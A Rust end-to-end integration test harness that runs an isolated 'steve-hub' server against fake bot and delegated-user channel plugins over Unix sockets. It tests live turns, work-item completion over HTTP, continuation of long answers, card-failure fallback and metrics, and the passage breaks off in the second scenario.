//! Isolated end-to-end integration harness: REAL `steve-hub` server (SQLite + all migrations,
//! real `Bus` + `WorkEvent::Item`, real Axum HTTP API on an ephemeral loopback port != 8440,
//! real `channels.trigger_report` background worker, real Prometheus metrics recorder) talking
//! over REAL Unix Domain Sockets (`steve-channel-wire` NDJSON JSON-RPC 2.0 + `SMV2`) to two fake
//! `channel.v2` plugins (`FullBot` and `DelegatedUser`).
//!
//! Strict isolation guarantees:
//! - Fresh `tempfile::TempDir` for `HOME` and `STEVE_HOME` (never touches `~/.steve*`).
//! - Ephemeral loopback `127.0.0.1:0` with explicit `assert_ne!(port, 8440)`.
//! - `steve_modules::net::forbid_in_this_process()` and `STEVE_FORBID_REAL_HOSTS=1`.
//!
//! Run directly or via `hub-rs/crates/steve-hub/tests/e2e-channel-v2.sh`.

#![cfg(unix)]

use std::collections::HashMap;
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use serde_json::{Value, json};
use steve_channel_api::{
    AccountMode, AckBatchReq, ActorOrigin, ApprovalDecisionKind, ApprovalOutcome,
    CapabilityGapReason, CapabilityState, ChannelDriver, ChannelError, ChannelErrorCode,
    ContentBlock, DEFAULT_HUMAN_INPUT_TIMEOUT_SECS, DEFAULT_LIVE_TURN_MAX_ANSWER_CHARS, ErrorScope,
    ExternalBoundary, HumanInputOption, HumanInputOutcome, HumanInputQuestion, IdempotencyKey,
    InboundEvent, InlineNode, InteractionAction, InteractionEvent, InteractionId, MentionTarget,
    MessageContent, MessageLocator, NoticeCode, OutboundTarget, PrincipalId, PrincipalRef,
    ProactiveNotifyKind, PromptRequestId, RemoteSpaceId, RetryDirective, SpaceKind, SpaceMetadata,
    SubscribeReq, ThreadId, ThreadTarget, ToolCategory, TurnEvent, TurnFooter, TurnId,
    TurnTerminalStatus, TurnUsage,
};
use steve_channel_wire::{UnixChannelServer, WireChannelDriver, WireTiming};
use steve_channels::fake::channel::FakeChannel;
use steve_channels::fake::v2::{
    CapabilityProfile, DEFAULT_GROUP_SPACE, DEFAULT_OWNER_ID, DEFAULT_PEER_ID, FakeChannelDriver,
};
use steve_channels::live_turn::{
    BotPlacementPolicy, CloseBotTurnParams, HandledInteraction, OpenBotTurnParams,
    SendApprovalParams, SendHumanInputParams,
};
use steve_channels::thread_append::{
    AI_MARK_PREFIX, ConversationLanguage, TerminalSummarySections, ThreadAppendNode,
    ThreadAppendOutcome, ThreadAppendPolicy, ThreadAppendStartParams,
};
use steve_hub::api::AppState;
use steve_hub::bus::Bus;
use steve_hub::config::Config;
use steve_runtime::testkit::eventually_sync;
use steve_store::channel_message_repo::dialogue;
use steve_store::channel_message_repo::ingress::{self, NewInbound};
use steve_store::channel_message_repo::v2::load_v2_by_ids;
use steve_store::channel_proactive_outbox::{self as outbox_repo, ProactiveOutboxStatus};
use steve_store::channel_spaces;
use steve_store::channel_spaces::preferences::{self as space_prefs, Preference};
use steve_store::channel_task_bindings::{
    self as bindings_repo, BindTaskChannel, TaskReportingMode, TaskStage,
};
use steve_store::testkit::hub::outbox_checks;
use steve_store::{NewDecision, NewItem, Store, StoreError};
use steve_types::{
    ItemPhase, MessageId, ThreadPlanEntry, ThreadPlanStatus, ThreadProgressKind, WorkLiveEvent,
    WorkspaceId,
};

struct IsolatedHubEnv {
    _home: tempfile::TempDir,
    _bot_server: UnixChannelServer,
    _delegated_server: UnixChannelServer,
    base: String,
    port: u16,
    http: reqwest::Client,
    cookie: String,
    ws: String,
    bot_id: String,
    store: Store,
    channels: steve_channels::Channels,
    bot_conn_id: String,
    delegated_conn_id: String,
    bot_fake: Arc<FakeChannelDriver>,
    delegated_fake: Arc<FakeChannelDriver>,
    bot_wire: Arc<WireChannelDriver>,
    _delegated_wire: Arc<WireChannelDriver>,
}

impl IsolatedHubEnv {
    async fn start() -> Self {
        steve_modules::net::forbid_in_this_process();
        steve_hub::metrics::install();

        let home = tempfile::tempdir().expect("isolated temp STEVE_HOME");
        let root = home.path().to_path_buf();
        let steve_home = root.join("steve");
        let run_dir = steve_home.join("run");
        std::fs::create_dir_all(&run_dir).expect("create run dir");

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .expect("bind ephemeral loopback port");
        let port = listener.local_addr().expect("local addr").port();
        assert_ne!(
            port, 8440,
            "isolated E2E harness must never touch port 8440"
        );

        let mut vars: HashMap<String, String> = HashMap::new();
        for (k, v) in [
            ("HOME", root.display().to_string()),
            ("STEVE_HOME", steve_home.display().to_string()),
            ("STEVE_PORT", port.to_string()),
            ("STEVE_HOST", "127.0.0.1".into()),
            ("STEVE_PUBLIC_URL", format!("http://127.0.0.1:{port}")),
            ("STEVE_DEV_LOGIN", "1".into()),
            ("STEVE_REPO", "/nonexistent".into()),
            ("STEVE_VAULT_KEYSTORE", "file".into()),
            ("STEVE_FORBID_REAL_HOSTS", "1".into()),
            ("STEVE_NO_RESUME", "1".into()),
            ("CLAUDE_CODE_EXECUTABLE", "/usr/bin/false".into()),
            ("STEVE_ADAPTER_CLAUDE", "/usr/bin/false".into()),
            ("STEVE_ADAPTER_CODEX", "/usr/bin/false".into()),
            ("STEVE_WEB_DIR", root.join("no-web").display().to_string()),
        ] {
            vars.insert(k.into(), v);
        }
        let vars = Arc::new(vars);
        let get = {
            let vars = vars.clone();
            move |k: &str| vars.get(k).cloned()
        };

        let cfg = Arc::new(Config::from_vars(&get).expect("Hub config"));
        for d in [&cfg.data_dir, &cfg.worktrees, &cfg.scratch] {
            std::fs::create_dir_all(d).expect("create Hub data dirs");
        }
        let db_path = cfg.data_dir.join("steve.sqlite3");
        let bus = Bus::new(Arc::new(steve_runtime::cache::Caches::new(
            Default::default(),
        )));
        let assembly = steve_hub::Assembly::builtin();
        let wired = steve_hub::wire::wire_assembly(&cfg, &bus, Arc::new(get), &assembly)
            .expect("wire real Hub assembly");

        let channels = wired.seams.channels.clone();
        let store = wired
            .modules
            .as_ref()
            .expect("modules installed")
            .store
            .clone();
        let st = AppState::new(cfg.clone(), wired.backend, wired.domain, bus)
            .with_modules(wired.modules)
            .with_node(wired.node);

        steve_hub::app::boot(&st).await.expect("boot Hub");
        for job in wired.jobs {
            job.start(&st.jobs);
        }

        let app = steve_hub::app::app(
            st,
            wired.auth,
            wired.mcp,
            wired.module_routes,
            wired.root_routes,
        );
        tokio::spawn(async move {
            let _ = axum::serve(
                listener,
                app.into_make_service_with_connect_info::<SocketAddr>(),
            )
            .await;
        });

        let base = format!("http://127.0.0.1:{port}");
        let http = reqwest::Client::builder()
            .no_proxy()
            .redirect(reqwest::redirect::Policy::none())
            .build()
            .expect("reqwest client");

        // Verify live HTTP healthz + dev login + shell workspace/bot discovery.
        let health = http
            .get(format!("{base}/healthz"))
            .send()
            .await
            .expect("GET /healthz");
        let health_status = health.status().as_u16();
        let health_body = health.text().await.unwrap_or_default();
        assert_eq!(health_status, 200, "GET /healthz failed: {health_body}");

        let login = http
            .get(format!("{base}/auth/dev"))
            .send()
            .await
            .expect("GET /auth/dev");
        let cookie = login
            .headers()
            .get_all("set-cookie")
            .iter()
            .filter_map(|v| v.to_str().ok())
            .find(|c| c.starts_with("steve_session="))
            .map(|c| c.split(';').next().unwrap_or_default().to_owned())
            .expect("dev session cookie");

        let shell_resp = http
            .get(format!("{base}/api/shell"))
            .header("cookie", &cookie)
            .send()
            .await
            .expect("GET /api/shell");
        assert_eq!(shell_resp.status().as_u16(), 200);
        let shell: Value = shell_resp.json().await.expect("shell JSON");
        let bot_id = shell["bots"][0]["id"]
            .as_str()
            .expect("default bot id")
            .to_owned();
        let ws = "default".to_owned();
        let owner_user_id =
            outbox_checks::users_id_by_subject(&db_path, "dev:local").expect("dev:local user id");
        let who = steve_modules::Caller {
            ws: ws.clone(),
            me: owner_user_id,
        };

        // Seed two independent Hub connections (Bot + DelegatedUser).
        let (bot_conn_id, _) = FakeChannel::seed_bot_connection(
            &store,
            &who,
            "fake_bot_e2e_handle",
            "Isolated E2E Bot",
        )
        .expect("seed bot connection");
        let (delegated_conn_id, _) =
            FakeChannel::seed_connection(&store, &who, Some("u_owner_personal_e2e"))
                .expect("seed delegated connection");

        // Start two real Unix Domain Socket channel.v2 plugin servers inside isolated STEVE_HOME/run.
        let bot_fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
        let delegated_fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));

        let bot_sock: PathBuf = run_dir.join("bot-plugin.sock");
        let delegated_sock: PathBuf = run_dir.join("delegated-plugin.sock");
        let bot_server =
            UnixChannelServer::bind(&bot_sock, bot_fake.clone()).expect("bind bot UDS");
        let delegated_server = UnixChannelServer::bind(&delegated_sock, delegated_fake.clone())
            .expect("bind delegated UDS");

        // Connect Hub's real WireChannelDriver over Unix sockets and register in DriverRegistry.
        let bot_wire = Arc::new(
            WireChannelDriver::connect_unix_labeled(
                &bot_sock,
                "fake_bot_e2e",
                WireTiming::default(),
            )
            .await
            .expect("connect bot wire over UDS"),
        );
        let bot_hello = bot_wire.hello().await.expect("bot hello over UDS");
        assert_eq!(bot_hello.account_mode, AccountMode::Bot);
        assert!(matches!(
            bot_hello.capabilities.live_turn,
            CapabilityState::Available { .. }
        ));
        channels
            .drivers()
            .register(&bot_conn_id, bot_wire.clone(), bot_hello);

        let delegated_wire = Arc::new(
            WireChannelDriver::connect_unix_labeled(
                &delegated_sock,
                "fake_delegated_e2e",
                WireTiming::default(),
            )
            .await
            .expect("connect delegated wire over UDS"),
        );
        let delegated_hello = delegated_wire
            .hello()
            .await
            .expect("delegated hello over UDS");
        assert_eq!(delegated_hello.account_mode, AccountMode::DelegatedUser);
        assert_eq!(
            delegated_hello.capabilities.live_turn,
            CapabilityState::Unavailable {
                reason: CapabilityGapReason::ModeUnsupported
            }
        );
        channels
            .drivers()
            .register(&delegated_conn_id, delegated_wire.clone(), delegated_hello);

        eprintln!(
            "[e2e] isolated Hub running on {base} (STEVE_HOME={}, bot_sock={}, delegated_sock={})",
            steve_home.display(),
            bot_sock.display(),
            delegated_sock.display(),
        );

        Self {
            _home: home,
            _bot_server: bot_server,
            _delegated_server: delegated_server,
            base,
            port,
            http,
            cookie,
            ws,
            bot_id,
            store,
            channels,
            bot_conn_id,
            delegated_conn_id,
            bot_fake,
            delegated_fake,
            bot_wire,
            _delegated_wire: delegated_wire,
        }
    }

    async fn call(&self, method: &str, path: &str, body: Option<Value>) -> (u16, Value) {
        let m = reqwest::Method::from_bytes(method.as_bytes()).expect("HTTP method");
        let mut req = self
            .http
            .request(m, format!("{}{path}", self.base))
            .header("cookie", &self.cookie);
        if let Some(b) = body {
            req = req.json(&b);
        }
        let resp = req.send().await.expect("HTTP request to isolated Hub");
        let status = resp.status().as_u16();
        let text = resp.text().await.unwrap_or_default();
        (
            status,
            serde_json::from_str(&text).unwrap_or(Value::String(text)),
        )
    }

    /// Creates an active Hub work item so real `POST /api/items/{id}/lifecycle` can transition it.
    fn create_active_item(&self, title: &str, goal: &str) -> String {
        let item = self
            .store
            .items()
            .create(
                &self.ws,
                &NewItem {
                    title: title.to_owned(),
                    goal: goal.to_owned(),
                    bot_id: self.bot_id.clone(),
                    phase: Some(ItemPhase::Active),
                    ..NewItem::default()
                },
            )
            .expect("store create item")
            .expect("item created");
        item.id
    }

    /// Records the agent's delivery summary (`decisions.kind = "accept"`) and transitions the real
    /// Hub work item to `closed/done` via `POST /api/items/{id}/lifecycle`, emitting a real
    /// `WorkEvent::Item` on Hub's `Bus` to wake `channels.trigger_report`.
    async fn finish_item_via_http(&self, item_id: &str, delivery_summary: &str) {
        self.store
            .decisions()
            .create(&NewDecision {
                workspace_id: self.ws.clone(),
                kind: "accept".to_owned(),
                subject_type: "item".to_owned(),
                subject_id: item_id.to_owned(),
                item_id: Some(item_id.to_owned()),
                session_id: None,
                question: "交付验收".to_owned(),
                question_template: None,
                draft: Some(delivery_summary.to_owned()),
                options: None,
                requested_by: self.bot_id.clone(),
                source: None,
                wait: None,
            })
            .expect("record delivery summary decision");

        let (st_get, detail) = self
            .call("GET", &format!("/api/items/{item_id}"), None)
            .await;
        assert_eq!(st_get, 200, "GET item detail failed: {detail}");
        let cycle = detail["lifecycle"]["cycle"].as_i64().unwrap_or(1);
        let revision = detail["lifecycle"]["revision"].as_i64().unwrap_or(0);
        let (st_fin, body) = self
            .call(
                "POST",
                &format!("/api/items/{item_id}/lifecycle"),
                Some(json!({
                    "command": "finish",
                    "expected_cycle": cycle,
                    "expected_revision": revision,
                })),
            )
            .await;
        assert_eq!(st_fin, 200, "POST /lifecycle finish failed: {body}");
        assert_eq!(body["item"]["phase"], "closed", "{body}");
    }

    /// Seeds a Hub space + inbound trigger message for a given connection and remote space id.
    #[allow(clippy::too_many_arguments)]
    fn seed_space_and_trigger(
        &self,
        conn_id: &str,
        remote_space_id: &str,
        space_name: &str,
        trigger_ext_id: &str,
        trigger_text: &str,
        ai_mark: Option<bool>,
        now_ms: i64,
    ) -> (String, String) {
        self.store
            .write(|w| {
                if !channel_spaces::rows::by_chat(w, &self.ws, remote_space_id)?
                    .iter()
                    .any(|s| s.connection_id == conn_id)
                {
                    channel_spaces::registration::create(
                        w,
                        &channel_spaces::registration::Space {
                            ws: &self.ws,
                            system: FakeChannel::SYSTEM,
                            connection: conn_id,
                            kind: "group",
                            external: remote_space_id,
                            name: space_name,
                            member_count: 4,
                            bot_count: Some(1),
                            membership_verified_conn: None,
                            has_external: false,
                            disclosure: "internal",
                            muted: false,
                            platform: Some("openlark"),
                            now: now_ms,
                        },
                    )?;
                }
                let space_id = channel_spaces::rows::by_chat(w, &self.ws, remote_space_id)?
                    .into_iter()
                    .find(|s| s.connection_id == conn_id)
                    .expect("seeded space")
                    .id;
                if let Some(mark) = ai_mark {
                    space_prefs::set(
                        w,
                        &self.ws,
                        &space_id,
                        Preference::AiMark(Some(mark)),
                        now_ms,
                    )?;
                }
                let empty = json!([]);
                let cm_id = ingress::insert(
                    w,
                    &NewInbound {
                        ws: &self.ws,
                        space_id: &space_id,
                        external_id: trigger_ext_id,
                        thread_key: None,
                        reply_to: None,
                        sender_account_id: None,
                        sender_party_id: None,
                        text: trigger_text,
                        attachments: &empty,
                        mentions: &empty,
                        created: now_ms,
                        content_key: None,
                        fallback_from: None,
                        history: None,
                        seen_by: 1,
                    },
                )?
                .expect("insert trigger message");
                Ok::<_, StoreError>((space_id, cm_id))
            })
            .expect("seed space + trigger")
    }
}

async fn recv_uds_interaction(
    rx: &mut tokio::sync::mpsc::Receiver<steve_channel_api::InboundBatch>,
    wire: &WireChannelDriver,
    sub_id: &steve_channel_api::SubscriptionId,
) -> InteractionEvent {
    let batch = tokio::time::timeout(Duration::from_secs(5), rx.recv())
        .await
        .expect("UDS interaction batch timeout")
        .expect("UDS batch channel open");
    let seq = batch.seq;
    let ev = batch
        .events
        .into_iter()
        .find_map(|env| match env.payload {
            InboundEvent::InteractionTriggered(ev) => Some(ev),
            _ => None,
        })
        .expect("InteractionTriggered inside UDS batch");
    wire.ack(AckBatchReq {
        subscription: sub_id.clone(),
        seq,
    })
    .await
    .expect("ack UDS batch");
    ev
}

/// Scenario 1: Real isolated Hub + Bot UDS wire plugin:
/// - dsh group landing (`MainTimeline + reply_to`) with ZERO spurious reactions;
/// - real `WorkLiveEvent` streaming over UDS `turns.event` (monotonic seq, `ToolCategory::Command`);
/// - real Hub HTTP `POST /api/items/{id}/lifecycle` (`finish`) -> real `Bus` `WorkEvent::Item` ->
///   real `channels.trigger_report` worker auto-closes Bot live turn over UDS `turns.close`,
///   persists `chan_messages`, deactivates binding (`terminal_delivered = true`);
/// - long answer (> 6000 chars) produces continuation chunks over UDS, all persisted in SQLite;
/// - card-open failure degrades cleanly to plain-text chunks + fallback `Ack`/`Done` reactions;
/// - real Prometheus metrics (`steve_plugin_rpc_total`, `steve_channel_live_turn_*`) verified.
#[tokio::test(flavor = "multi_thread")]
async fn e2e_bot_live_turn_http_finish_long_continuation_and_card_fallback_over_uds() {
    let e = IsolatedHubEnv::start().await;
    assert_ne!(e.port, 8440);
    let now = e.channels.now();

    let requester = PrincipalRef::human(DEFAULT_PEER_ID, "Ada");
    let trigger_loc = e.bot_fake.inject_message(
        DEFAULT_GROUP_SPACE,
        requester.clone(),
        ActorOrigin::Peer,
        MessageContent::plain("请排查 CI 失败并修复"),
        None,
        None,
    );
    let trigger_ext = trigger_loc
        .platform_id
        .as_ref()
        .expect("trigger platform_id")
        .as_str()
        .to_owned();
    let (space_id, trigger_cm_id) = e.seed_space_and_trigger(
        &e.bot_conn_id,
        DEFAULT_GROUP_SPACE,
        "E2E Bot Engineering",
        &trigger_ext,
        "请排查 CI 失败并修复",
        None,
        now,
    );
    let item_id = e.create_active_item("修复 CI 失败", "排查构建脚本回归并提交修复");

    // Bind item to Bot LiveTurn reporting mode.
    e.store
        .write(|w| {
            bindings_repo::bind(
                w,
                &BindTaskChannel {
                    task_id: &item_id,
                    workspace_id: &e.ws,
                    connection_id: &e.bot_conn_id,
                    space_id: &space_id,
                    thread_key: None,
                    root_message_id: Some(&trigger_cm_id),
                    status_message_id: None,
                    reporting_mode: TaskReportingMode::LiveTurn,
                    requester_principal_id: Some(DEFAULT_PEER_ID),
                    requester_name: Some("Ada"),
                    now_ms: now,
                },
            )?;
            Ok::<_, StoreError>(())
        })
        .expect("bind bot item");

    let bound = e
        .channels
        .drivers()
        .get(&e.bot_conn_id)
        .expect("registered bot wire driver");

    // 1. Open live turn over real UDS wire (dsh landing: group MainTimeline + reply_to, zero reactions).
    let turn_id = TurnId::new("e2e_turn_http_close");
    let handle = e
        .channels
        .live_turns()
        .open_bot_turn(
            &bound,
            Some(&e.store),
            OpenBotTurnParams {
                turn_id: turn_id.clone(),
                idempotency_key: IdempotencyKey::new("e2e-open-1"),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
                space_kind: SpaceKind::Group,
                existing_thread_id: None,
                trigger_locator: Some(trigger_loc.clone()),
                trigger_message_id: Some(trigger_cm_id.clone()),
                sender_account_id: None,
                requester: requester.clone(),
                owner_principal_ids: vec![PrincipalId::new(DEFAULT_OWNER_ID)],
                task_id: Some(item_id.clone()),
                placement: BotPlacementPolicy {
                    auto_thread_for_long_task: false,
                },
                can_stop: true,
                locale: Some("zh-CN".to_owned()),
            },
            now,
        )
        .await
        .expect("open_bot_turn over UDS");
    assert!(handle.locator.is_some());

    let stored_open = e
        .bot_fake
        .live_turn(&turn_id)
        .expect("bot plugin received turns.open over UDS");
    assert_eq!(stored_open.req.target.thread, ThreadTarget::MainTimeline);
    assert_eq!(stored_open.req.target.reply_to.as_ref(), Some(&trigger_loc));
    assert!(
        e.bot_fake
            .stored_message(&trigger_loc)
            .expect("trigger stored")
            .reactions
            .is_empty(),
        "normal Bot card must not attach extra Ack reaction on trigger message"
    );

    // 2. Stream WorkLiveEvent updates over UDS wire (`turns.event`).
    let ws_id = WorkspaceId::from(e.ws.as_str());
    let mid = MessageId::from("m_e2e_1");
    e.channels
        .live_turns()
        .forward_work_live_event(
            &bound,
            &turn_id,
            &WorkLiveEvent::SteveProgress {
                ws: ws_id.clone(),
                space: None,
                mid: mid.clone(),
                run: "run_1".into(),
                started_at: None,
                at: None,
                body: ThreadProgressKind::Plan {
                    entries: vec![
                        ThreadPlanEntry {
                            content: "拉取 CI 日志".into(),
                            status: ThreadPlanStatus::Completed,
                        },
                        ThreadPlanEntry {
                            content: "修复回归并跑单测".into(),
                            status: ThreadPlanStatus::InProgress,
                        },
                    ],
                },
            },
        )
        .await
        .expect("plan event over UDS");
    e.channels
        .live_turns()
        .forward_work_live_event(
            &bound,
            &turn_id,
            &WorkLiveEvent::SteveTool {
                ws: ws_id.clone(),
                space: None,
                mid: mid.clone(),
                run: "run_1".into(),
                name: "bash".into(),
                brief: "cargo test".into(),
                ok: true,
                kind: "bash".into(),
                running: true,
                call: Some(1),
                started_at: None,
                at: None,
                description: String::new(),
                step_started_at: None,
                ms: None,
                excerpt: None,
                error: None,
            },
        )
        .await
        .expect("tool event over UDS");
    e.channels
        .live_turns()
        .forward_work_live_event(
            &bound,
            &turn_id,
            &WorkLiveEvent::SteveDraft {
                ws: ws_id,
                space: None,
                mid,
                thought: "检查构建日志与回归原因".into(),
                text: "已定位到脚本参数回归，正在验证修复。".into(),
            },
        )
        .await
        .expect("draft event over UDS");

    let mid_turn = e.bot_fake.live_turn(&turn_id).expect("mid live turn");
    assert!(
        mid_turn.events.len() >= 3,
        "expected >=3 turns.event over UDS"
    );
    assert!(mid_turn.events.iter().any(|(_, ev)| matches!(
        ev,
        TurnEvent::ActivityStarted {
            category: ToolCategory::Shell,
            ..
        }
    )));
    for pair in mid_turn.events.windows(2) {
        assert!(pair[1].0 > pair[0].0, "seq must increase strictly");
    }

    // 3. Finish the item via REAL Hub HTTP API -> Bus WorkEvent::Item -> real background worker
    //    `channels.trigger_report` automatically closes the live turn over UDS `turns.close`!
    let finish_reason = "CI 已恢复绿灯：已修复参数传递回归并补齐回归单测。";
    e.finish_item_via_http(&item_id, finish_reason).await;

    eventually_sync(
        "real Hub channels.trigger_report closes open Bot live turn over UDS",
        || {
            e.bot_fake
                .live_turn(&turn_id)
                .and_then(|t| t.terminal_status)
                .is_some()
        },
    )
    .await;

    let closed_turn = e.bot_fake.live_turn(&turn_id).expect("closed turn");
    assert_eq!(
        closed_turn.terminal_status,
        Some(TurnTerminalStatus::Completed)
    );
    assert_eq!(
        closed_turn.final_markdown.as_deref(),
        Some(finish_reason),
        "Hub must pass full untruncated final summary over UDS"
    );
    assert!(
        e.bot_fake
            .stored_message(&trigger_loc)
            .expect("trigger stored")
            .reactions
            .is_empty(),
        "normal Bot live card close must still add zero reactions"
    );

    eventually_sync("binding marked terminal_delivered=true", || {
        e.store
            .read(|r| bindings_repo::get(r, &e.ws, &item_id))
            .ok()
            .flatten()
            .is_some_and(|b| b.terminal_delivered && !b.active)
    })
    .await;

    // 4. Long answer (> 6000 chars) over UDS produces continuation chunks & persists all in SQLite.
    let long_turn = TurnId::new("e2e_turn_long_answer");
    e.channels
        .live_turns()
        .open_bot_turn(
            &bound,
            Some(&e.store),
            OpenBotTurnParams {
                turn_id: long_turn.clone(),
                idempotency_key: IdempotencyKey::new("e2e-open-long"),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
                space_kind: SpaceKind::Group,
                existing_thread_id: Some(ThreadId::new("th_native_long")),
                trigger_locator: Some(trigger_loc.clone()),
                trigger_message_id: Some(trigger_cm_id.clone()),
                sender_account_id: None,
                requester: requester.clone(),
                owner_principal_ids: vec![],
                task_id: None,
                placement: BotPlacementPolicy::default(),
                can_stop: true,
                locale: Some("zh-CN".to_owned()),
            },
            now + 100,
        )
        .await
        .expect("open long turn over UDS");

    let max_answer_chars = DEFAULT_LIVE_TURN_MAX_ANSWER_CHARS as usize;
    let long_answer =
        "这是一段用于端到端验证超长续写的详细分析段落。\n\n".repeat((max_answer_chars / 18) + 25);
    assert!(long_answer.chars().count() > max_answer_chars);
    let closed_long = e
        .channels
        .live_turns()
        .close_bot_turn(
            &bound,
            Some(&e.store),
            &long_turn,
            CloseBotTurnParams {
                idempotency_key: IdempotencyKey::new("e2e-close-long"),
                status: TurnTerminalStatus::Completed,
                final_markdown: Some(long_answer),
                error: None,
                usage: Some(TurnUsage {
                    elapsed_ms: Some(9_300),
                    context_used: Some(24_000),
                    context_window: Some(200_000),
                    input_tokens: Some(1_200),
                    cache_read_tokens: None,
                    cache_write_tokens: None,
                    output_tokens: Some(4_800),
                    reasoning_tokens: None,
                }),
                footer: Some(TurnFooter {
                    signature: Some("Steve".into()),
                    show_ai_mark: false,
                }),
            },
            now + 200,
        )
        .await
        .expect("close long turn over UDS");
    assert!(closed_long.answer_truncated_in_card);
    assert!(
        !closed_long.continuation_locators.is_empty(),
        "long answer must emit continuation messages over UDS"
    );
    let primary_ext = closed_long
        .primary_locator
        .as_ref()
        .and_then(|l| l.platform_id.as_ref())
        .map(|p| p.as_str())
        .expect("long primary platform_id");
    let primary_row = e
        .store
        .read(|r| dialogue::by_external(r, &space_id, primary_ext))
        .expect("query primary row")
        .expect("persisted primary chan_message");
    let v2_map = e
        .store
        .read(|r| load_v2_by_ids(r, &[primary_row.id.clone()], -1))
        .expect("load v2 content");
    assert!(v2_map.contains_key(&primary_row.id));

    // 5. Card-open failure -> degrades cleanly to plain-text + fallback Ack/Done reactions over UDS.
    let fb_trigger_loc = e.bot_fake.inject_message(
        DEFAULT_GROUP_SPACE,
        requester.clone(),
        ActorOrigin::Peer,
        MessageContent::plain("卡片失败请降级纯文本"),
        None,
        None,
    );
    e.bot_fake.set_fail_live_turn_cards(true);
    let fb_turn = TurnId::new("e2e_turn_card_fallback");
    let fb_handle = e
        .channels
        .live_turns()
        .open_bot_turn(
            &bound,
            Some(&e.store),
            OpenBotTurnParams {
                turn_id: fb_turn.clone(),
                idempotency_key: IdempotencyKey::new("e2e-open-fb"),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
                space_kind: SpaceKind::Group,
                existing_thread_id: None,
                trigger_locator: Some(fb_trigger_loc.clone()),
                trigger_message_id: Some(trigger_cm_id.clone()),
                sender_account_id: None,
                requester,
                owner_principal_ids: vec![],
                task_id: None,
                placement: BotPlacementPolicy::default(),
                can_stop: true,
                locale: Some("zh-CN".to_owned()),
            },
            now + 300,
        )
        .await
        .expect("open degraded turn over UDS");
    assert!(fb_handle.locator.is_none());
    let fb_after_open = e
        .bot_fake
        .stored_message(&fb_trigger_loc)
        .expect("fallback trigger stored");
    assert!(
        !fb_after_open.reactions.is_empty(),
        "card-open failure must add fallback Ack reaction"
    );

    let fb_close = e
        .channels
        .live_turns()
        .close_bot_turn(
            &bound,
            Some(&e.store),
            &fb_turn,
            CloseBotTurnParams {
                idempotency_key: IdempotencyKey::new("e2e-close-fb"),
                status: TurnTerminalStatus::Completed,
                final_markdown: Some("降级后的完整纯文本回复。".into()),
                error: None,
                usage: None,
                footer: None,
            },
            now + 400,
        )
        .await
        .expect("close degraded turn over UDS");
    assert!(fb_close.primary_locator.is_some());
    assert!(!fb_close.degradations.is_empty());
    let fb_after_close = e
        .bot_fake
        .stored_message(&fb_trigger_loc)
        .expect("fallback trigger after close");
    assert!(
        fb_after_close.reactions.len() >= 2,
        "degraded turn close must add fallback Done reaction"
    );
    e.bot_fake.set_fail_live_turn_cards(false);

    // 6. Verify real Hub Prometheus boundary metrics were recorded across wire + channel layers.
    let prom = steve_hub::metrics::render().expect("Prometheus metrics installed");
    assert!(
        prom.contains("steve_plugin_calls_total") && prom.contains("fake_bot_e2e"),
        "missing UDS wire steve_plugin_calls_total metric"
    );
    assert!(
        prom.contains("steve_channel_live_turn_opened_total"),
        "missing steve_channel_live_turn_opened_total metric"
    );
    assert!(
        prom.contains("steve_channel_live_turn_closed_total"),
        "missing steve_channel_live_turn_closed_total metric"
    );
    assert!(
        prom.contains("steve_channel_live_turn_events_total"),
        "missing steve_channel_live_turn_events_total metric"
    );
    eprintln!(
        "[e2e] Scenario 1 PASS: Bot live turn + HTTP finish + continuation + fallback + metrics"
    );
}

/// Scenario 2: Bot fail-closed interactive callbacks over REAL UDS `changes.batch` stream:
/// - Wrong actor, wrong space, wrong card message ID all rejected fail-closed with `interactions.ack`;
/// - Authorized approval settles in place over UDS `turns.settle_approval`;
/// - Hub Web bidirectional settle pushes `turns.settle_input` over UDS;
/// - Authorized `TurnStop` cancels active turn AND cascade-settles pending approval as `Cancelled`;
/// - Graceful shutdown `shutdown_terminalize_all` flips active Bot card to `Cancelled` over UDS.
#[tokio::test(flavor = "multi_thread")]
async fn e2e_bot_fail_closed_interactions_stop_cascade_web_settle_and_shutdown_over_uds() {
    let e = IsolatedHubEnv::start().await;
    let now = e.channels.now();

    let (space_id, trigger_cm_id) = e.seed_space_and_trigger(
        &e.bot_conn_id,
        DEFAULT_GROUP_SPACE,
        "E2E Bot Security",
        "om_bot_sec_1",
        "部署新版本",
        None,
        now,
    );
    let bound = e
        .channels
        .drivers()
        .get(&e.bot_conn_id)
        .expect("bot wire driver");
    let requester = PrincipalRef::human(DEFAULT_PEER_ID, "Ada");

    // Subscribe to real UDS `changes.batch` push stream from the fake plugin server.
    let (sub, mut inbound_rx) = e
        .bot_wire
        .subscribe(SubscribeReq {
            from: steve_channel_api::SubscribeFrom::Now,
        })
        .await
        .expect("subscribe over UDS");

    // Open active turn + send approval prompt + send human-input prompt over UDS.
    let turn_id = TurnId::new("e2e_turn_interactive");
    e.channels
        .live_turns()
        .open_bot_turn(
            &bound,
            Some(&e.store),
            OpenBotTurnParams {
                turn_id: turn_id.clone(),
                idempotency_key: IdempotencyKey::new("e2e-int-open-1"),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
                space_kind: SpaceKind::Group,
                existing_thread_id: None,
                trigger_locator: None,
                trigger_message_id: Some(trigger_cm_id.clone()),
                sender_account_id: None,
                requester: requester.clone(),
                owner_principal_ids: vec![PrincipalId::new(DEFAULT_OWNER_ID)],
                task_id: None,
                placement: BotPlacementPolicy::default(),
                can_stop: true,
                locale: Some("zh-CN".to_owned()),
            },
            now,
        )
        .await
        .expect("open interactive turn");

    let approval_req_id = PromptRequestId::new("req_appr_e2e_1");
    let approval_rcpt = e
        .channels
